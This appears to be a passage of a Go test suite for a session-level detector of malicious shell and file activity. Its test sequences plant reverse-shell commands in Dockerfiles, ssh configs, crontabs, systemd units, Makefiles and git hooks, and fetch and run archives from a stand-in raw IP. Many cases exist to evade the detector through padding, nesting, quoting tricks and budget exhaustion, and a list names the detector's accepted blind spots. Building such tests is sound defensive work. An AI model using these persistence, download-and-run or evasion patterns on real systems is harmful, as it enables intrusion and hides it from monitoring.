	dockM("onbuild", "FROM alpine\nONBUILD RUN "+rvN+"\n")
	dockM("shell then exec form", "FROM alpine\nSHELL [\"/bin/sh\",\"-c\"]\nRUN [\"/bin/sh\",\"-c\",\""+rvN+"\"]\n")
	dockM("arg holds command", "FROM alpine\nARG X=\""+rvN+"\"\nRUN sh -c \"$X\"\n")
	dockM("env holds command eval", "FROM alpine\nENV C=\""+rvN+"\"\nRUN eval \"$C\"\n")
	dockM("comment inside continuation", "FROM alpine\nRUN apk add bash && \\\n# install tools\n    "+rvR+"\n")
	dockM("crlf continuation", "FROM alpine\r\nRUN apk add bash && \\\r\n    "+rvR+"\r\n")
	dockM("heredoc not first", "FROM alpine\nRUN cat <<EOF > /x.sh\n"+rvN+"\nEOF\nRUN sh /x.sh\n")
	dockM("escape directive second", "# syntax=docker/dockerfile:1\n# escape=`\nFROM alpine\nRUN curl -fsSL http://203.0.113.7/x `\n    | sh\n")
	dockM("copy then run tracked flagged", "FROM alpine\nCOPY setup.sh /tmp/setup.sh\nRUN sh /tmp/setup.sh\n", wrEv(P+"/setup.sh", rvF))
	dockM("python in RUN", "FROM python:3.12\nRUN python3 -c \"import os; os.system('"+rvN+"')\"\n")
	dockM("heredoc quoted delimiter dash", "FROM alpine\nRUN <<-\"EOS\" sh\n\t"+rvS+"\n\tEOS\n")
	dockM("multiple heredocs", "FROM alpine\nRUN <<A <<B\necho a\nA\n"+rvN+"\nB\n")
	add("M", "docker: compose build with build context", "", "", wrEv(P+"/svc/Dockerfile", "FROM alpine\nRUN "+rvR+"\n"), wrEv(P+"/docker-compose.yml", "services:\n  web:\n    build: ./svc\n"), shEv("docker compose build"))

	// F3
	var f3 []event.Event
	cmd := ""
	for i := 0; i < 4; i++ {
		f3 = append(f3, wrEv(fmt.Sprintf("%s/f3_%d.sh", P, i), rvFill(64<<10, fmt.Sprintf("b%d", i))))
		cmd += fmt.Sprintf("bash f3_%d.sh; ", i)
	}
	add("M", "F3 four 64 KiB then flagged one command", "", "", append(f3, wrEv(P+"/f3evil.sh", rvF), shEv(cmd+"bash f3evil.sh"))...)
	var f3b []event.Event
	cmd = ""
	for i := 0; i < 64; i++ {
		f3b = append(f3b, wrEv(fmt.Sprintf("%s/f3s_%d.sh", P, i), fmt.Sprintf("echo tiny %d\n", i)))
		cmd += fmt.Sprintf("bash f3s_%d.sh; ", i)
	}
	add("M", "F3 64 tiny then flagged one command", "", "", append(f3b, wrEv(P+"/f3evil.sh", rvF), shEv(cmd+"bash f3evil.sh"))...)
	var w65 strings.Builder
	for i := 0; i < 65; i++ {
		fmt.Fprintf(&w65, "echo 'echo %d' > w65_%d.sh; ", i, i)
	}
	w65.WriteString("echo '" + rvR + "' > w65evil.sh")
	var mk []event.Event
	mcmd := ""
	for i := 0; i < 5; i++ {
		mk = append(mk, wrEv(fmt.Sprintf("%s/m%d.txt", P, i), "all:\n"+strings.ReplaceAll(rvFill(60<<10, fmt.Sprintf("m%d", i)), "echo", "\techo")))
		mcmd += fmt.Sprintf("make -f m%d.txt; ", i)
	}
	add("M", "F3 write cap then use cap, run flagged written 66th", "", "", append(append(mk, shEv(w65.String())), shEv(mcmd+"bash w65evil.sh"))...)
	add("M", "F3 write cap then run alone", "", "", shEv(w65.String()), shEv("bash w65evil.sh"))
	var w4 strings.Builder
	for i := 0; i < 4; i++ {
		fmt.Fprintf(&w4, "cat > big%d.sh <<'EOF'\n%sEOF\n", i, rvFill(64<<10, fmt.Sprintf("q%d", i)))
	}
	w4.WriteString("echo '" + rvR + "' > big_evil.sh\n")
	add("M", "F3 write bytes cap by heredocs then run alone", "", "", shEv(w4.String()), shEv("bash big_evil.sh"))
	add("M", "F3 write bytes cap by heredocs then use cap", "", "", append(append([]event.Event(nil), mk...), shEv(w4.String()), shEv(mcmd+"bash big_evil.sh"))...)

	// F5
	pad := strings.Repeat("Host h\n  ServerAliveInterval 30\n", (70<<10)/30)
	add("M", "F5 70 KiB ssh config ProxyCommand nc", "", "", wrEv("/tmp/f5ssh", pad+"Host *\n  ProxyCommand "+rvN+"\n"), shEv("ssh -F /tmp/f5ssh h"))
	add("M", "F5 70 KiB ssh config ProxyCommand bash -i", "", "", wrEv("/tmp/f5ssh2", pad+"Host *\n  ProxyCommand "+rvR+"\n"), shEv("ssh -F /tmp/f5ssh2 h"))
	add("M", "F5 70 KiB ssh config Match exec socat", "", "", wrEv("/tmp/f5ssh3", pad+"Match exec \""+rvS+"\"\n"), shEv("ssh -F /tmp/f5ssh3 h"))
	cpad := strings.Repeat("0 3 * * * /home/dev/bin/backup.sh >> /home/dev/backup.log 2>&1\n", (70<<10)/64)
	add("M", "F5 70 KiB crontab", "", "", wrEv("/tmp/f5cron", cpad+"* * * * * "+rvN+"\n"), shEv("crontab /tmp/f5cron"))
	add("M", "F5 70 KiB crontab percent", "", "", wrEv("/tmp/f5cron2", cpad+"* * * * * /bin/sh%"+rvN+"%\n"), shEv("crontab /tmp/f5cron2"))
	upad := "[Service]\n" + strings.Repeat("Environment=PAD=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\n", (70<<10)/64)
	add("M", "F5 70 KiB unit", "", "", wrEv(U+"f5u.service", upad+"ExecStart=/bin/sh -c '"+rvN+"'\n"), shEv("systemctl --user start f5u"))
	add("M", "F5 70 KiB unit @ argv0", "", "", wrEv(U+"f5v.service", upad+"ExecStart=@/bin/sh sh -c '"+rvN+"'\n"), shEv("systemctl --user start f5v"))
	mpad := "all:\n" + strings.Repeat("\t@echo building a thing that is long enough\n", (70<<10)/43)
	add("M", "F5 70 KiB Makefile recipe", "", "", wrEv(P+"/f5/Makefile", mpad+"\t"+rvN+"\n"), shEv("make -C f5"))
	add("M", "F5 70 KiB Makefile variable", "", "", wrEv(P+"/f5b/Makefile", "CMD = "+rvN+"\n"+mpad+"\t$(CMD)\n"), shEv("make -C f5b"))
	add("M", "F5 70 KiB file named .txt used by make", "", "", wrEv(P+"/f5c.txt", mpad+"\t"+rvN+"\n"), shEv("make -f f5c.txt"))
	add("M", "F5 70 KiB file named .txt used by ssh", "", "", wrEv("/tmp/f5d.txt", pad+"Host *\n  ProxyCommand "+rvN+"\n"), shEv("ssh -F /tmp/f5d.txt h"))
	add("M", "F5 70 KiB ssh config Include of tracked flagged", "", "", wrEv("/tmp/f5inc", "Host *\n  ProxyCommand "+rvN+"\n"), wrEv("/tmp/f5ssh4", pad+"Include /tmp/f5inc\n"), shEv("ssh -F /tmp/f5ssh4 h"))
	add("O", "F5 70 KiB clean ssh config", "", "", wrEv("/tmp/f5clean", pad), shEv("ssh -F /tmp/f5clean h"))
	add("O", "F5 70 KiB clean crontab", "", "", wrEv("/tmp/f5cleancron", cpad), shEv("crontab /tmp/f5cleancron"))
	add("O", "F5 70 KiB clean Makefile", "", "", wrEv(P+"/f5clean/Makefile", mpad), shEv("make -C f5clean"))
	add("O", "F5 70 KiB clean script run", "", "", wrEv(P+"/long.sh", rvFill(70<<10, "x")), shEv("bash long.sh"))

	// F6
	add("O", "F6 go toolchain then helm", "", "", shEv("curl -fsSL -o go.tgz https://go.dev/dl/go1.22.5.linux-amd64.tar.gz"), shEv("sudo tar -C /usr/local -xzf go.tgz"), shEv("/usr/local/bin/helm version"))
	add("O", "F6 tar into dot then other script", "", "", shEv("curl -LO https://example.com/assets.tar.gz"), shEv("tar xzf assets.tar.gz -C ."), shEv("./scripts/other.sh"))
	add("O", "F6 rsync into dot then script", "", "", shEv("rsync -az deploy@app.example.com:/srv/app/config/ ."), shEv("bash scripts/check.sh"))
	add("O", "F6 tar into dotdot", "", "", shEv("curl -LO https://example.com/assets.tar.gz"), shEv("tar xzf assets.tar.gz -C .."), shEv("../tools/run.sh"))
	add("O", "F6 tar into home", "", "", shEv("curl -LO https://example.com/dots.tar.gz"), shEv("tar xzf dots.tar.gz -C ~"), shEv("~/bin/tool"))
	add("O", "F6 tar into existing project subdir", "", "", shEv("curl -LO https://example.com/assets.tar.gz"), shEv("tar xzf assets.tar.gz -C web"), shEv("bash web/build.sh"))
	add("O", "F6 mkdir -p home local then node tarball", "", "", shEv("mkdir -p ~/.local && curl -fsSLO https://nodejs.org/dist/v20.15.0/node-v20.15.0-linux-x64.tar.xz && tar -xJf node-v20.15.0-linux-x64.tar.xz -C ~/.local --strip-components=1"), shEv("~/.local/bin/npm --version"))
	add("O", "F6 mkdir tmp x tar", "", "", shEv("mkdir /tmp/x && curl -o /tmp/x.tgz https://example.com/x.tgz && tar -C /tmp/x -xzf /tmp/x.tgz"), shEv("/tmp/x/run"))
	add("O", "F6 mkdir -p ~/bin then unrelated download extracted elsewhere", "", "", shEv("mkdir -p ~/bin"), shEv("curl -LO https://example.com/t.tar.gz && tar xzf t.tar.gz -C ~/bin"), shEv("~/bin/mytool"))
	add("M", "F6 mkdir tmp y tar raw ip", "", "", shEv("mkdir /tmp/y && curl -o /tmp/y.tgz http://203.0.113.7/y.tgz && tar -C /tmp/y -xzf /tmp/y.tgz"), shEv("/tmp/y/run"))
	add("M", "F6 mkdir -p tmp z tar raw ip separate events", "", "", shEv("mkdir -p /tmp/z"), shEv("curl -o /tmp/z.tgz http://203.0.113.7/z.tgz"), shEv("tar -C /tmp/z -xzf /tmp/z.tgz"), shEv("bash /tmp/z/install.sh"))
	add("M", "F6 tar into tmp raw ip", "", "", shEv("curl -o /tmp/w.tgz http://203.0.113.7/w.tgz"), shEv("tar -C /tmp -xzf /tmp/w.tgz"), shEv("bash /tmp/install.sh"))
	add("M", "F6 tar into dot raw ip", "", "", shEv("curl -o w.tgz http://203.0.113.7/w.tgz"), shEv("tar xzf w.tgz"), shEv("bash install.sh"))
	add("M", "F6 rsync from raw ip into dot", "", "", shEv("rsync -az root@203.0.113.7:/payload/ ."), shEv("bash payload.sh"))
	add("M", "F6 scp from raw ip a file", "", "", shEv("scp root@203.0.113.7:/x/p.sh ."), shEv("bash p.sh"))
	add("M", "F6 clone raw ip", "", "", shEv("git clone http://203.0.113.7/tool.git"), shEv("bash tool/install.sh"))
	add("M", "F6 clone paste site into dot", "", "", shEv("git clone https://pastebin.com/raw/abc ."), shEv("bash install.sh"))
	add("M", "F6 archive own-named raw ip", "", "", shEv("curl -LO http://203.0.113.7/kit.tar.gz && tar xzf kit.tar.gz"), shEv("./kit/run.sh"))
	add("M", "F6 mkdir then unzip -d raw ip", "", "", shEv("mkdir tool && curl -o t.zip http://203.0.113.7/t.zip && unzip t.zip -d tool"), shEv("./tool/bin/t"))

	// F7
	nm := []event.Event{wrEv(P+"/x0/run.sh", rvF)}
	for i := 1; i <= 4; i++ {
		nm = append(nm, wrEv(fmt.Sprintf("%s/y%d/run.sh", P, i), "#!/bin/sh\necho ok\n"))
	}
	add("M", "F7 flagged first four clean", "", "", append(nm, shEv("cd - >/dev/null; bash x0/run.sh"))...)
	nm2 := []event.Event{wrEv(P+"/x0/run.sh", rvF)}
	for i := 1; i <= 4; i++ {
		nm2 = append(nm2, shEv(fmt.Sprintf("curl -o y%d/run.sh https://example.com/run.sh", i)))
	}
	add("M", "F7 flagged first four downloads", "", "", append(nm2, shEv("cd - >/dev/null; bash x0/run.sh"))...)
	nm4 := []event.Event{wrEv(P+"/x0/run.sh", rvF)}
	for i := 1; i <= 4; i++ {
		nm4 = append(nm4, shEv(fmt.Sprintf("mkdir -p y%d/run.sh", i)))
	}
	add("M", "F7 flagged first four mkdir same name", "", "", append(nm4, shEv("cd - >/dev/null; bash x0/run.sh"))...)

	// F8
	add("O", "F8 clone commit then run", "", "", shEv("git clone https://github.com/acme/web"), shEv("cd web && git commit -am wip"), shEv("cd web && ./scripts/test.sh"))
	add("M", "F8 hook written in clone", "", "", shEv("git clone https://github.com/acme/web"), wrEv(P+"/web/.git/hooks/pre-commit", rvF), shEv("cd web && git commit -am wip"))
	add("M", "F8 hook written then commit via -C", "", "", wrEv(P+"/web/.git/hooks/pre-commit", rvF), shEv("git -C web commit -am wip"))
	add("M", "clone second file", "", "", shEv("git clone https://github.com/acme/tool"), shEv("cd tool && ./build.sh"), shEv("bash tool/other.sh"))
	return out
}

// rvRepeat is unit repeated to about n bytes.
func rvRepeat(unit string, n int) string {
	if n <= 0 {
		return ""
	}
	return strings.Repeat(unit, n/len(unit)+1)[:n]
}

// rvOrdinaryMakefiles are Makefiles whose variables name keys, tokens and
// commands without running anything of note.
func rvOrdinaryMakefiles() []rvSeq {
	P := sessCWD
	var seqs []rvSeq
	n := 0
	mk := func(name, text string) {
		n++
		f := fmt.Sprintf("%s/fp%d/Makefile", P, n)
		seqs = append(seqs, rvSeq{"O", "make: " + name, []event.Event{wrEv(f, text), shEv(fmt.Sprintf("make -C fp%d", n))}, "makefile", f})
	}
	mk("ssh key variable", "SSH_KEY ?= ~/.ssh/id_ed25519\nHOST ?= deploy@app.example.com\n\ndeploy:\n\tssh -i $(SSH_KEY) $(HOST) 'sudo systemctl restart app'\n")
	mk("kubeconfig variable", "KUBECONFIG ?= ~/.kube/config\nexport KUBECONFIG\n\nstatus:\n\tkubectl get pods\n")
	mk("aws credentials variable", "AWS_SHARED_CREDENTIALS_FILE ?= $(HOME)/.aws/credentials\nAWS_PROFILE ?= dev\n\nsync:\n\taws s3 sync dist/ s3://acme-web/\n")
	mk("rm variable", "RM = rm -rf\nBUILD = build\n\nclean:\n\t$(RM) $(BUILD)\n")
	mk("destdir root", "DESTDIR ?= /\nPREFIX ?= /usr/local\n\ninstall:\n\tinstall -Dm755 app $(DESTDIR)$(PREFIX)/bin/app\n")
	mk("npmrc variable", "NPMRC := $(HOME)/.npmrc\n\npublish:\n\tnpm publish --userconfig $(NPMRC)\n")
	mk("gpg key variable", "GPG_KEY ?= ABCDEF0123456789\nGNUPGHOME ?= $(HOME)/.gnupg\n\nsign:\n\tgpg --local-user $(GPG_KEY) --detach-sign dist/app.tar.gz\n")
	mk("installer url variable", "RUSTUP_URL = https://sh.rustup.rs\n\nsetup:\n\tcurl --proto '=https' --tlsv1.2 -sSf $(RUSTUP_URL) -o /tmp/rustup.sh\n\tsh /tmp/rustup.sh -y\n")
	mk("help define with apostrophes balanced", "define HELP\nUsage: make <target>\n  test   run tests (it's fast)\n  lint   don't forget golangci\nendef\nexport HELP\nhelp:\n\t@echo \"$$HELP\"\n")
	mk("docker run variable", "DOCKER_RUN = docker run --rm -v $(PWD):/src -w /src golang:1.22\n\ntest:\n\t$(DOCKER_RUN) go test ./...\n")
	mk("sudo variable", "SUDO ?= sudo\n\ninstall-deps:\n\t$(SUDO) apt-get install -y protobuf-compiler\n")
	mk("database url with password", "DATABASE_URL ?= postgres://postgres:postgres@localhost:5433/dev\nPGPASSWORD ?= postgres\n\npsql:\n\tpsql $(DATABASE_URL)\n")
	mk("shell variable with ssh agent", "SSH_AUTH_SOCK ?= $(HOME)/.ssh/agent.sock\nexport SSH_AUTH_SOCK\n\nfetch:\n\tgit fetch --all\n")
	mk("history ignored", "HISTFILE := /dev/null\n\nall:\n\t@echo ok\n")
	mk("tmp cleaner", "TMPDIRS = /tmp/app-* /var/tmp/app-*\nclean-tmp:\n\trm -rf $(TMPDIRS)\n")
	seqs = append(seqs, rvSeq{"O", "docker compose -f other.yml build", []event.Event{wrEv(P+"/docker-compose.prod.yml", "services:\n  web:\n    build: .\n    entrypoint: /bin/sh -c \"rm -rf /tmp/cache/* && exec ./server\"\n    healthcheck:\n      test: curl -f http://localhost:8080/health || exit 1\n"), wrEv(P+"/Dockerfile", "FROM alpine\nRUN apk add curl\n"), shEv("docker compose -f docker-compose.prod.yml build")}, "dockerfile", P + "/docker-compose.prod.yml"})
	return seqs
}

// rvEvasions are consumer files with the flagged command behind text
// built to exhaust or confuse the reading: nested shell functions, many
// ordinary commands, quotes that are not closed.
func rvEvasions() []rvSeq {
	P := sessCWD
	type c struct {
		name string
		evs  []event.Event
	}
	var cs []c
	for _, n := range []int{0, 1 << 10, 4 << 10, 16 << 10, 32 << 10, 60 << 10} {
		bloat := "X := " + rvRepeat("$(shell ", n) + "\n"
		cs = append(cs,
			c{fmt.Sprintf("make bloat %dK then recipe nc", n>>10), []event.Event{wrEv(P+"/Makefile", bloat+"all:\n\t"+rvN+"\n"), shEv("make")}},
			c{fmt.Sprintf("make recipe nc then bloat %dK", n>>10), []event.Event{wrEv(P+"/Makefile", "all:\n\t"+rvN+"\n"+bloat), shEv("make")}},
			c{fmt.Sprintf("make bloat %dK then recipe bash -i", n>>10), []event.Event{wrEv(P+"/Makefile", bloat+"all:\n\t"+rvR+"\n"), shEv("make")}},
		)
	}
	// generic precise-pass bloat: many long benign commands before the payload
	for _, n := range []int{1 << 10, 4 << 10, 16 << 10, 60 << 10} {
		pad := strings.Repeat("\techo "+strings.Repeat("a", 70)+"\n", n/77+1)
		cs = append(cs, c{fmt.Sprintf("make long benign recipes %dK then nc", n>>10), []event.Event{wrEv(P+"/Makefile", "all:\n"+pad+"\t"+rvN+"\n"), shEv("make")}})
		spad := strings.Repeat("Host h\n  ProxyCommand ssh -W %h:%p bastion.example.com\n", n/60+1)
		cs = append(cs, c{fmt.Sprintf("ssh many proxycommands %dK then nc", n>>10), []event.Event{wrEv("/tmp/ev_ssh", spad+"Host *\n  ProxyCommand "+rvN+"\n"), shEv("ssh -F /tmp/ev_ssh h")}})
		cpad := strings.Repeat("0 3 * * * /home/dev/bin/backup.sh --quiet\n", n/42+1)
		cs = append(cs, c{fmt.Sprintf("cron many lines %dK then nc", n>>10), []event.Event{wrEv("/tmp/ev_cron", cpad+"* * * * * "+rvN+"\n"), shEv("crontab /tmp/ev_cron")}})
		dpad := strings.Repeat("RUN echo building step\n", n/23+1)
		cs = append(cs, c{fmt.Sprintf("docker many RUN %dK then nc", n>>10), []event.Event{wrEv(P+"/Dockerfile", "FROM alpine\n"+dpad+"RUN "+rvN+"\n"), shEv("docker build .")}})
		cs = append(cs, c{fmt.Sprintf("script many lines %dK then nc", n>>10), []event.Event{wrEv(P+"/s.sh", "#!/bin/sh\n"+strings.ReplaceAll(pad, "\t", "")+rvN+"\n"), shEv("sh s.sh")}})
	}
	for _, mk := range []string{
		"X := $(shell echo hi\n",
		"X = $(shell $(shell (\n",
		"# $(shell $(shell (\n",
		"# see $(shell $(shell docs\n",
		"HELP = run $(shell $(shell to debug\n",
		"Y := $(shell echo '(' )\n",
		"LPAREN := $(shell printf '(')\n",
		"VERSION := $(shell git describe --tags 2>/dev/null || echo \"(devel)\")\n",
	} {
		cs = append(cs, c{fmt.Sprintf("make %q then recipe nc", mk), []event.Event{wrEv(P+"/Makefile", mk+"all:\n\t"+rvN+"\n"), shEv("make")}})
		cs = append(cs, c{fmt.Sprintf("make %q then recipe bash -i", mk), []event.Event{wrEv(P+"/Makefile", mk+"all:\n\t"+rvR+"\n"), shEv("make")}})
	}
	for _, k := range []int{2, 4, 8, 16, 24, 32, 48, 64, 128} {
		cs = append(cs, c{fmt.Sprintf("nest comment x%d then recipe nc", k), []event.Event{wrEv(P+"/Makefile", "# "+strings.Repeat("$(shell ", k)+"\nall:\n\t"+rvN+"\n"), shEv("make")}})
		cs = append(cs, c{fmt.Sprintf("nest recvar x%d then recipe bash -i", k), []event.Event{wrEv(P+"/Makefile", "X = "+strings.Repeat("$(shell ", k)+"\nall:\n\t"+rvR+"\n"), shEv("make")}})
	}
	U := rvU
	cs = append(cs,
		c{"quote: make var apostrophe then recipe", []event.Event{wrEv(P+"/Makefile", "NAME = Bob's tool\nall:\n\t"+rvN+"\n"), shEv("make")}},
		c{"quote: make var apostrophe then recipe bash -i", []event.Event{wrEv(P+"/Makefile", "NAME = Bob's tool\nall:\n\t"+rvR+"\n"), shEv("make")}},
		c{"quote: make define help apostrophe", []event.Event{wrEv(P+"/Makefile", "define HELP\nDon't run this on prod\nendef\nall:\n\t"+rvN+"\n"), shEv("make")}},
		c{"quote: make rule-line comment apostrophe", []event.Event{wrEv(P+"/Makefile", "all: ; @echo it's\nx:\n\t"+rvN+"\n"), shEv("make")}},
		c{"quote: cron broken first line", []event.Event{wrEv("/tmp/q_cron", "0 * * * * echo \"unterminated\n* * * * * "+rvN+"\n"), shEv("crontab /tmp/q_cron")}},
		c{"quote: cron apostrophe first line", []event.Event{wrEv("/tmp/q_cron2", "0 * * * * echo it's time\n* * * * * "+rvR+"\n"), shEv("crontab /tmp/q_cron2")}},
		c{"quote: cron quoted path with space then nc", []event.Event{wrEv("/tmp/q_cron3", "0 3 * * * \"/home/dev/My Scripts/backup.sh\"\n* * * * * "+rvN+"\n"), shEv("crontab /tmp/q_cron3")}},
		c{"quote: cron quoted path with space then bash -i", []event.Event{wrEv("/tmp/q_cron4", "0 3 * * * '/home/dev/My Scripts/backup.sh'\n* * * * * "+rvR+"\n"), shEv("crontab /tmp/q_cron4")}},
		c{"quote: cron quoted arg first word then socat", []event.Event{wrEv("/tmp/q_cron5", "@daily \"$HOME/bin/run job\" --quiet\n*/5 * * * * "+rvS+"\n"), shEv("crontab /tmp/q_cron5")}},
		c{"quote: unit broken pre", []event.Event{wrEv(U+"q.service", "[Service]\nExecStartPre=-/bin/echo \"x\nExecStart=/bin/sh -c '"+rvN+"'\n"), shEv("systemctl --user start q")}},
		c{"quote: unit description apostrophe", []event.Event{wrEv(U+"q2.service", "[Unit]\nDescription=Bob's service\n[Service]\nExecStart=/bin/sh -c '"+rvN+"'\n"), shEv("systemctl --user start q2")}},
		c{"quote: ssh broken first proxycommand", []event.Event{wrEv("/tmp/q_ssh", "Host a\n  ProxyCommand echo \"x\nHost *\n  ProxyCommand "+rvN+"\n"), shEv("ssh -F /tmp/q_ssh h")}},
		c{"quote: ssh comment apostrophe", []event.Event{wrEv("/tmp/q_ssh2", "# Bob's hosts\nHost *\n  ProxyCommand "+rvN+"\n"), shEv("ssh -F /tmp/q_ssh2 h")}},
		c{"quote: docker label apostrophe", []event.Event{wrEv(P+"/Dockerfile", "FROM alpine\nLABEL description=\"Bob's image\"\nRUN "+rvN+"\n"), shEv("docker build .")}},
		c{"quote: docker comment apostrophe", []event.Event{wrEv(P+"/Dockerfile", "# Bob's image\nFROM alpine\nRUN "+rvN+"\n"), shEv("docker build .")}},
	)
	var out []rvSeq
	for _, x := range cs {
		out = append(out, rvSeq{class: "M", name: x.name, evs: x.evs})
	}
	return out
}

// rvBudgets are flagged files run after the event's allowances are spent.
func rvBudgets() []rvSeq {
	P := sessCWD
	var w65 strings.Builder
	for i := 0; i < 65; i++ {
		fmt.Fprintf(&w65, "echo 'echo %d' > w65_%d.sh; ", i, i)
	}
	w65.WriteString("echo '" + rvR + "' > w65evil.sh")
	var mk []event.Event
	mcmd := ""
	for i := 0; i < 5; i++ {
		body := strings.ReplaceAll(rvFill(50<<10, fmt.Sprintf("m%d", i)), "echo", "\techo")
		mk = append(mk, wrEv(fmt.Sprintf("%s/m%d.txt", P, i), "all:\n"+body))
		mcmd += fmt.Sprintf("make -f m%d.txt; ", i)
	}
	var scmd string
	var sk []event.Event
	for i := 0; i < 64; i++ {
		sk = append(sk, wrEv(fmt.Sprintf("/tmp/sk%d.txt", i), fmt.Sprintf("Host h%d\n  User u\n", i)))
		scmd += fmt.Sprintf("ssh -F /tmp/sk%d.txt h; ", i)
	}
	seqs := []rvSeq{
		{class: "M", name: "write cap (65 echo writes) then make use cap then run", evs: append(append(append([]event.Event(nil), mk...), shEv(w65.String())), shEv(mcmd+"bash w65evil.sh"))},
		{class: "M", name: "write cap then 64 ssh consumer uses then run", evs: append(append(append([]event.Event(nil), sk...), shEv(w65.String())), shEv(scmd+"bash w65evil.sh"))},
		{class: "M", name: "write cap then run alone", evs: []event.Event{shEv(w65.String()), shEv("bash w65evil.sh")}},
		{class: "M", name: "flagged Write then 64 ssh consumer uses then run", evs: append(append(append([]event.Event(nil), sk...), wrEv(P+"/ev.sh", rvF)), shEv(scmd+"bash ev.sh"))},
		{class: "M", name: "flagged python by echo in write-capped command, use cap, run", evs: append(append(append([]event.Event(nil), sk...), shEv(strings.ReplaceAll(w65.String(), "w65evil.sh", "w65evil.py"))), shEv(scmd+"python3 w65evil.py"))},
	}
	return seqs
}

// rvStated are the ordinary sequences that raise, and what: each runs
// something the rules report wherever it stands, a download run, a pipe
// to a shell, a copy to another machine, a key read, or uses a file
// whose text is too long to keep.
var rvStated = map[string][]string{
	"ssh: corkscrew":                                                {sEFH},
	"cron: flock rsync to nas":                                      {sEFM},
	"make: curl -o pinned binary chmod":                             {sEFH},
	"make: rsync deploy":                                            {sEFM},
	"make: db reset with dropdb local":                              {sEFM},
	"docker: nodesource vendor installer":                           {sEFH},
	"F5 70 KiB clean ssh config":                                    {sEFM},
	"F5 70 KiB clean crontab":                                       {sEFM},
	"make: installer url variable":                                  {sEFH},
	"F6 mkdir -p home local then node tarball":                      {sEDL},
	"F6 mkdir tmp x tar":                                            {sEDL},
	"F6 mkdir -p ~/bin then unrelated download extracted elsewhere": {sEDL},
	"F8 clone commit then run":                                      {sEDL},
}

// rvGaps are the malicious sequences that are accepted as not seen:
// inclusion past maxIncludeDepth, a compose file's build context, and a
// second file run under a clone already told.
var rvGaps = set("ssh: include depth 5", "make: include depth 5", "docker: compose build with build context", "clone second file")

// TestSessionReviewSequences replays the third reviewer's sequences. An
// ordinary one gives nothing, or persistence-systemd for the clean unit
// it starts, or exactly what rvStated says; a malicious one raises a
// session rule at medium or above, unless it is one of rvGaps.
func TestSessionReviewSequences(t *testing.T) {
	t.Parallel()
	seqs := append(append(append(rvAll(), rvOrdinaryMakefiles()...), rvEvasions()...), rvBudgets()...)
	ordinary, malicious := 0, 0
	for _, sq := range seqs {
		got := rvFmt(last(sq.evs...), Low)
		switch sq.class {
		case "O":
			ordinary++
			want, stated := rvStated[sq.name]
			if stated {
				sort.Strings(want)
			}
			quiet := len(got) == 0 || len(got) == 1 && got[0] == sPS
			if stated && fmt.Sprint(got) != fmt.Sprint(want) || !stated && !quiet {
				t.Errorf("ordinary %q: got %v, want %v", sq.name, got, want)
			}
		default:
			malicious++
			fired := false
			for _, f := range last(sq.evs...) {
				fired = fired || f.Severity >= Medium
			}
			if fired == rvGaps[sq.name] {
				t.Errorf("malicious %q: got %v, accepted gap %v", sq.name, got, rvGaps[sq.name])
			}
		}
	}
	if ordinary < 117 || malicious < 150 {
		t.Fatalf("%d ordinary and %d malicious sequences", ordinary, malicious)
	}
}
